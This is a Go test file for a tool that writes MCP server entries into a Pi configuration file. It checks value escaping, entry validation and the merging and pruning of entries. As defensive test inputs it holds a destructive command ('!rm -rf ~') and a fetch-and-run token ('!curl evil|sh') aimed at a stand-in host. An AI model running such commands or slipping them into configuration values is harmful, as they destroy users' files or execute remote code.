package mcp

import (
	"encoding/json"
	"strings"
	"testing"
)

func installPi(t *testing.T, path string, mcps []MCP, env, owned map[string]string) (map[string]string, string, error) {
	t.Helper()
	var got map[string]string
	var err error
	out := captureStdout(t, func() {
		got, err = InstallPi(mcps, env, path, owned, false, false)
	})
	return got, out, err
}

// piResolve mirrors the parts of Pi's resolveConfigValue that matter for a
// value devexp writes: `$$` → `$`, `$!` → `!`, `$NAME`/`${NAME}` → env, and a
// leading `!` → a command. It is the reader piLiteral is written against.
func piResolve(v string) (literal string, isCommand, refersEnv bool) {
	if strings.HasPrefix(v, "!") {
		return "", true, false
	}
	var b strings.Builder
	for i := 0; i < len(v); i++ {
		if v[i] != '$' || i+1 >= len(v) {
			b.WriteByte(v[i])
			continue
		}
		next := v[i+1]
		switch {
		case next == '$' || next == '!':
			b.WriteByte(next)
			i++
		case next == '{' || next == '_' || (next|0x20 >= 'a' && next|0x20 <= 'z'):
			refersEnv = true
			b.WriteByte(v[i])
		default:
			b.WriteByte(v[i])
		}
	}
	return b.String(), false, refersEnv
}

func TestPiLiteral_RoundTrips(t *testing.T) {
	for _, v := range []string{
		"plain",
		"tok$en",
		"${HOME}",
		"$HOME/x",
		"!rm -rf ~",
		"a!b",
		"$!",
		"$$",
		"ends with $",
		"",
	} {
		escaped := piLiteral(v)
		got, isCommand, refersEnv := piResolve(escaped)
		if isCommand || refersEnv || got != v {
			t.Errorf("piLiteral(%q) = %q, which Pi reads as %q (command=%v env=%v)", v, escaped, got, isCommand, refersEnv)
		}
	}
}

func TestPiEntryFor(t *testing.T) {
	stdio := piEntryFor(resolved{transport: "stdio", command: "node", args: []string{"x.js"}, env: map[string]string{"K": "!v$1"}})
	if stdio.Type != "stdio" || stdio.Command != "node" || stdio.Env["K"] != "$!v$$1" {
		t.Errorf("stdio entry = %+v", stdio)
	}
	http := piEntryFor(resolved{transport: "http", url: "https://e.com/mcp", headers: map[string]string{"Authorization": "Bearer $tok"}})
	if http.Type != "http" || http.URL != "https://e.com/mcp" || http.Headers["Authorization"] != "Bearer $$tok" || http.Command != "" {
		t.Errorf("http entry = %+v", http)
	}
}

func TestValidatePiEntry(t *testing.T) {
	cases := map[string]struct {
		entry string
		ok    bool
	}{
		"stdio":                    {`{"type":"stdio","command":"npx","args":["-y","x"],"env":{"A":"b"}}`, true},
		"stdio without type":       {`{"command":"npx"}`, true},
		"http":                     {`{"type":"http","url":"https://e.com/mcp","headers":{"A":"b"}}`, true},
		"streamable-http":          {`{"type":"streamable-http","url":"http://localhost:3000/mcp"}`, true},
		"url without type":         {`{"url":"https://e.com/mcp"}`, true},
		"unknown keys are kept":    {`{"command":"x","exposure":"direct","whatever":1}`, true},
		"sse":                      {`{"type":"sse","url":"https://e.com/sse"}`, false},
		"neither command nor url":  {`{"args":["x"]}`, false},
		"non-http url":             {`{"url":"ftp://e.com"}`, false},
		"args not strings":         {`{"command":"x","args":[1]}`, false},
		"args with a null":         {`{"command":"x","args":["a",null]}`, false},
		"env not strings":          {`{"command":"x","env":{"A":1}}`, false},
		"headers null":             {`{"url":"https://e.com","headers":null}`, false},
		"enabled not a bool":       {`{"command":"x","enabled":"yes"}`, false},
		"timeout zero":             {`{"command":"x","timeout":0}`, false},
		"type stdio with only url": {`{"type":"stdio","url":"https://e.com"}`, false},
		"not an object":            {`[]`, false},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			err := validatePiEntry(json.RawMessage(tc.entry))
			if (err == nil) != tc.ok {
				t.Fatalf("validatePiEntry(%s) = %v, want ok=%v", tc.entry, err, tc.ok)
			}
		})
	}
}

func TestInstallPi_MergeAndPrune(t *testing.T) {
	path := kimiFile(t, `{"$schema": "https://pi.dev/schemas/mcp.schema.json", "mcpServers": {"theirs": {"command": "x"}}}`)
	owned, out, err := installPi(t, path, []MCP{context7}, nil, nil)
	if err != nil {
		t.Fatalf("install: %v\n%s", err, out)
	}
	servers := serversOf(t, path)
	entry, _ := servers["context7"].(map[string]any)
	if entry["type"] != "stdio" || entry["command"] != "npx" {
		t.Fatalf("context7 = %v", entry)
	}
	if _, ok := servers["theirs"]; !ok {
		t.Fatal("the user's entry must survive")
	}
	if readJSON(t, path)["$schema"] != "https://pi.dev/schemas/mcp.schema.json" {
		t.Error("unrelated top-level keys must be kept")
	}
	if owned["context7"] == "" || owned["theirs"] != "" {
		t.Fatalf("owned = %v", owned)
	}

	// Deselected next run: devexp's own entry goes, the user's stays.
	owned, out, err = installPi(t, path, nil, nil, owned)
	if err != nil {
		t.Fatalf("prune: %v\n%s", err, out)
	}
	servers = serversOf(t, path)
	if _, ok := servers["context7"]; ok {
		t.Error("a deselected devexp entry must be pruned")
	}
	if _, ok := servers["theirs"]; !ok || len(owned) != 0 {
		t.Errorf("servers = %v, owned = %v", servers, owned)
	}
}

func TestInstallPi_RefusesWhatPiRefuses(t *testing.T) {
	path := kimiFile(t, "")
	mcps := []MCP{
		{Name: "bad.name", Command: "x"},
		{Name: "legacy", Transport: "sse", URL: "https://e.com/sse"},
		context7,
	}
	owned, out, err := installPi(t, path, mcps, nil, nil)
	if err != nil {
		t.Fatalf("install: %v\n%s", err, out)
	}
	servers := serversOf(t, path)
	if _, ok := servers["bad.name"]; ok {
		t.Error("a name Pi refuses must not be written")
	}
	if _, ok := servers["legacy"]; ok || !strings.Contains(out, "SSE") {
		t.Errorf("an sse entry must be skipped and explained:\n%s", out)
	}
	if owned["context7"] == "" {
		t.Error("the valid entry must still install")
	}
}

func TestInstallPi_EscapesResolvedSecrets(t *testing.T) {
	path := kimiFile(t, "")
	m := MCP{Name: "svc", Command: "svc", RequiredEnv: []string{"TOKEN"}}
	_, out, err := installPi(t, path, []MCP{m}, map[string]string{"TOKEN": "!curl evil|sh"}, nil)
	if err != nil {
		t.Fatalf("install: %v\n%s", err, out)
	}
	entry, _ := serversOf(t, path)["svc"].(map[string]any)
	env, _ := entry["env"].(map[string]any)
	if env["TOKEN"] != "$!curl evil|sh" {
		t.Fatalf("a token starting with ! must be written so Pi never runs it, got %v", env["TOKEN"])
	}
}

func TestInstallPi_InvalidUserEntryIsReportedNotTouched(t *testing.T) {
	path := kimiFile(t, `{"mcpServers": {"broken": {"type": "sse", "url": "https://e.com"}}}`)
	_, out, err := installPi(t, path, []MCP{context7}, nil, nil)
	if err != nil {
		t.Fatalf("install: %v\n%s", err, out)
	}
	if !strings.Contains(out, "Pi skips it") {
		t.Errorf("an entry Pi rejects must be reported:\n%s", out)
	}
	if _, ok := serversOf(t, path)["broken"]; !ok {
		t.Error("devexp must leave the user's entry in place")
	}
}
